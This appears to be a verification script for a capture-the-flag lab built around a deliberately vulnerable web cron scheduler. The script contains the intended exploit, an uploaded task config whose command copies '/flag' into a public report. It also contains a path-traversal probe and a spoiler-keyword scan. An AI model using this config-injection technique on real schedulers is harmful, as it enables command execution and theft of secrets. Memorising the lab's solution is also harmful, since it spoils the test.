#!/usr/bin/env bash
set -u -o pipefail

LEVEL_DIR=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd)
COMPOSE="$LEVEL_DIR/docker/docker-compose.yaml"
PORT="${LAB_PORT:-18842}"
FLAG="${LAB_FLAG-}"
[ -n "$FLAG" ] || FLAG="flag{local_$(openssl rand -hex 16)}"
BASE="http://127.0.0.1:$PORT"
export LAB_FLAG="$FLAG"
CONTAINER=""
TMP=$(mktemp -d)
PASS=0
FAIL=0

cleanup() {
  docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1 || true
  rm -rf "$TMP"
}
trap cleanup EXIT

pass() { PASS=$((PASS+1)); printf "PASS %02d %s\n" "$PASS" "$1"; }
fail() { FAIL=$((FAIL+1)); printf "FAIL %02d %s\n       expected: %s\n       actual: %s\n" "$FAIL" "$1" "$2" "$3"; }
assert_contains() {
  local name="$1" file="$2" expected="$3"
  if grep -Fq -- "$expected" "$file"; then pass "$name"; else fail "$name" "contains $expected" "$(head -c 300 "$file" | tr "\n" " ")"; fi
}
assert_not_contains() {
  local name="$1" file="$2" banned="$3"
  if grep -Fq -- "$banned" "$file"; then fail "$name" "absent: $banned" "$(grep -F -- "$banned" "$file" | head -1)"; else pass "$name"; fi
}
assert_status() {
  local name="$1" expected="$2" actual="$3"
  if [ "$actual" = "$expected" ]; then pass "$name"; else fail "$name" "HTTP $expected" "HTTP $actual"; fi
}

wait_ready() {
  local i
  for i in $(seq 1 90); do
    if curl -fsS "$BASE/" -o "$TMP/wait.html" 2>/dev/null; then return 0; fi
    sleep 1
  done
  echo "service did not become ready" >&2
  return 1
}

up() {
  docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1 || true
  docker compose -f "$COMPOSE" up -d --build >/dev/null 2>&1 || { echo "compose up failed" >&2; exit 1; }
  CONTAINER=$(docker compose -f "$COMPOSE" ps -q nightshift-42 | head -1)
  wait_ready
}

wait_report() { # $1 report name, $2 秒 -> 0 出现
  local i limit=$(( ${2:-90} / 3 ))
  for i in $(seq 1 "$limit"); do
    if curl -fsS -o /dev/null "$BASE/reports/$1" 2>/dev/null; then return 0; fi
    sleep 3
  done
  return 1
}

########## 准备任务配置 ##########
printf 'NAME=disk-patrol\nSCHEDULE=* * * * *\nCOMMAND=/bin/sh -c '"'"'date >> /data/nightshift/reports/disk-patrol.log'"'"'\n' > "$TMP/normal.cron"
printf 'NAME=kernel-audit\nSCHEDULE=* * * * *\nCOMMAND=cat /flag > /data/nightshift/reports/kernel-audit.log\n' > "$TMP/exploit.cron"
printf 'NAME=BadName\nSCHEDULE=* * * * *\nCOMMAND=echo hi\n' > "$TMP/badname.cron"
printf 'NAME=bad-schedule\nSCHEDULE=* * * * * *\nCOMMAND=echo hi\n' > "$TMP/badsched.cron"
printf 'NAME=no-cmd\nSCHEDULE=* * * * *\n' > "$TMP/nocmd.cron"
printf 'plain text\n' > "$TMP/notes.txt"
printf '%s' "$FLAG" > "$TMP/flag.expected"

########## 启动 ##########
up

########## 隔离性 ##########
hostip=$(docker inspect -f '{{json .NetworkSettings.Ports}}' "$CONTAINER")
if echo "$hostip" | grep -q '127.0.0.1' && ! echo "$hostip" | grep -q '"HostIp":"0.0.0.0"'; then
  pass "容器端口仅绑定回环"
else
  fail "容器端口仅绑定回环" "HostIp=127.0.0.1" "$hostip"
fi
priv=$(docker inspect -f '{{.HostConfig.Privileged}}' "$CONTAINER")
[ "$priv" = "false" ] && pass "容器非特权" || fail "容器非特权" "false" "$priv"
mem=$(docker inspect -f '{{.HostConfig.Memory}}' "$CONTAINER")
[ "$mem" != "0" ] && pass "内存上限已设置" || fail "内存上限已设置" "非 0" "$mem"

########## 页面 ##########
curl -fsS "$BASE/" -o "$TMP/index.html"
assert_contains "总览节点概况" "$TMP/index.html" "节点概况"
assert_contains "总览调度守护" "$TMP/index.html" "调度守护运行中"
curl -fsS "$BASE/tasks" -o "$TMP/tasks.html"
assert_contains "任务页新建入口" "$TMP/tasks.html" "新建任务"
curl -fsS "$BASE/tasks/upload" -o "$TMP/upload.html"
assert_contains "导入页配置说明" "$TMP/upload.html" "NAME"

########## 正常业务 ##########
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/normal.cron" "$BASE/tasks/upload")
assert_status "正常任务导入" "303" "$code"
curl -fsS "$BASE/tasks/detail?id=disk-patrol" -o "$TMP/detail_normal.html"
assert_contains "详情显示周期" "$TMP/detail_normal.html" "* * * * *"
assert_contains "详情显示命令" "$TMP/detail_normal.html" "disk-patrol.log"
curl -fsS "$BASE/logs" -o "$TMP/logs1.html"
assert_contains "审计记录安装" "$TMP/logs1.html" "安装任务"
for i in $(seq 1 5); do
  docker exec "$CONTAINER" ls /etc/cron.d/ > "$TMP/crond1.txt" 2>/dev/null
  grep -q 'nightshift-disk-patrol' "$TMP/crond1.txt" && break
  sleep 2
done
assert_contains "调度目录已安装" "$TMP/crond1.txt" "nightshift-disk-patrol"
if wait_report disk-patrol.log 90; then pass "周期任务按时执行"; else fail "周期任务按时执行" "90 秒内生成报告" "未生成"; fi
curl -fsS "$BASE/reports/disk-patrol.log" -o "$TMP/patrol.txt"
assert_contains "巡检报告含时间" "$TMP/patrol.txt" "UTC"
curl -fsS "$BASE/reports" -o "$TMP/reports.html"
assert_contains "报告列表收录" "$TMP/reports.html" "disk-patrol.log"

########## 负对照 ##########
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/notes.txt" "$BASE/tasks/upload")
assert_status "非 .cron 配置拒绝" "400" "$code"
code=$(curl -s -o "$TMP/badname.html" -w "%{http_code}" -F "file=@$TMP/badname.cron" "$BASE/tasks/upload")
assert_status "非法任务名拒绝" "400" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/badsched.cron" "$BASE/tasks/upload")
assert_status "非法周期拒绝" "400" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/nocmd.cron" "$BASE/tasks/upload")
assert_status "缺字段配置拒绝" "400" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" --data-urlencode "name=multi-line" --data-urlencode "schedule=* * * * *" --data-urlencode "command=echo a
echo b" "$BASE/tasks/new")
assert_status "多行命令拒绝" "400" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" "$BASE/flag")
assert_status "标记文件不可直连" "404" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" "$BASE/reports/no-such.log")
assert_status "不存在报告 404" "404" "$code"
code=$(curl -s --path-as-is -o /dev/null -w "%{http_code}" "$BASE/reports/../flag")
assert_status "报告路径穿越 404" "404" "$code"

########## 预期利用：任务配置落地调度守护 ##########
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/exploit.cron" "$BASE/tasks/upload")
assert_status "利用任务导入" "303" "$code"
if wait_report kernel-audit.log 90; then pass "利用任务被调度执行"; else fail "利用任务被调度执行" "90 秒内生成报告" "未生成"; fi
curl -fsS "$BASE/reports/kernel-audit.log" -o "$TMP/got.flag"
if cmp -s "$TMP/flag.expected" "$TMP/got.flag"; then
  pass "报告逐字符取回标记内容"
else
  fail "报告逐字符取回标记内容" "$FLAG" "$(cat "$TMP/got.flag")"
fi

########## 重启后存活 ##########
m1=$(docker exec "$CONTAINER" stat -c '%Y' /data/nightshift/reports/kernel-audit.log)
docker compose -f "$COMPOSE" restart >/dev/null 2>&1
wait_ready
CONTAINER=$(docker compose -f "$COMPOSE" ps -q nightshift-42 | head -1)
curl -fsS "$BASE/tasks" -o "$TMP/tasks_after.html"
assert_contains "重启后任务仍登记" "$TMP/tasks_after.html" "kernel-audit"
docker exec "$CONTAINER" ls /etc/cron.d/ > "$TMP/crond2.txt"
assert_contains "重启后调度目录重装" "$TMP/crond2.txt" "nightshift-kernel-audit"
persist=0
for i in $(seq 1 30); do
  m2=$(docker exec "$CONTAINER" stat -c '%Y' /data/nightshift/reports/kernel-audit.log 2>/dev/null || echo 0)
  if [ "$m2" != "0" ] && [ "$m2" != "$m1" ]; then persist=1; break; fi
  sleep 3
done
[ "$persist" = "1" ] && pass "重启后任务仍被调度执行" || fail "重启后任务仍被调度执行" "mtime 变化" "保持 $m1"

########## 停用后失效 ##########
curl -fsS -o /dev/null -X POST -d "id=kernel-audit" "$BASE/tasks/toggle"
curl -fsS "$BASE/tasks/detail?id=kernel-audit" -o "$TMP/detail_off.html"
assert_contains "停用状态可见" "$TMP/detail_off.html" "停用"
sleep 4
docker exec "$CONTAINER" ls /etc/cron.d/ > "$TMP/crond3.txt"
assert_not_contains "停用后调度项移除" "$TMP/crond3.txt" "nightshift-kernel-audit"
curl -fsS "$BASE/logs" -o "$TMP/logs2.html"
assert_contains "审计记录停用" "$TMP/logs2.html" "停用任务"
m3=$(docker exec "$CONTAINER" stat -c '%Y' /data/nightshift/reports/kernel-audit.log)
sleep 70
m4=$(docker exec "$CONTAINER" stat -c '%Y' /data/nightshift/reports/kernel-audit.log)
[ "$m3" = "$m4" ] && pass "停用后不再执行" || fail "停用后不再执行" "mtime 不变" "$m3 → $m4"

########## 无剧透扫描 ##########
for p in index.html tasks.html upload.html detail_normal.html reports.html logs1.html detail_off.html; do
  f="$TMP/$p"
  if grep -Eiq 'CVE|payload|webshell|bypass|exploit|漏洞|flag\{' "$f"; then
    fail "页面无剧透（$p）" "无安全关键词" "$(grep -Eio 'CVE|payload|webshell|bypass|exploit|漏洞|flag\{' "$f" | head -3 | tr "\n" " ")"
  else
    pass "页面无剧透（$p）"
  fi
done
for p in index.html tasks.html upload.html reports.html logs1.html; do
  assert_not_contains "页面无标记路径（$p）" "$TMP/$p" "/flag"
done

########## 重置后复测 ##########
docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1
up
curl -fsS "$BASE/tasks" -o "$TMP/tasks_fresh.html"
assert_contains "重置后任务清零" "$TMP/tasks_fresh.html" "暂无任务"
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/exploit.cron" "$BASE/tasks/upload")
assert_status "重置后利用任务导入" "303" "$code"
if wait_report kernel-audit.log 90; then pass "重置后调度执行"; else fail "重置后调度执行" "90 秒内生成报告" "未生成"; fi
curl -fsS "$BASE/reports/kernel-audit.log" -o "$TMP/got2.flag"
if cmp -s "$TMP/flag.expected" "$TMP/got2.flag"; then
  pass "重置后利用仍成立"
else
  fail "重置后利用仍成立" "$FLAG" "$(cat "$TMP/got2.flag")"
fi

########## 收尾 ##########
docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1
left=$(docker ps -a --filter "name=nightshift-42" -q)
[ -z "$left" ] && pass "测后无残留容器" || fail "测后无残留容器" "无" "$left"
vol=$(docker volume ls -q --filter "name=nightshift42-data")
[ -z "$vol" ] && pass "测后无残留数据卷" || fail "测后无残留数据卷" "无" "$vol"

printf "\n== 结果：PASS %d，FAIL %d ==\n" "$PASS" "$FAIL"
[ "$FAIL" -eq 0 ]
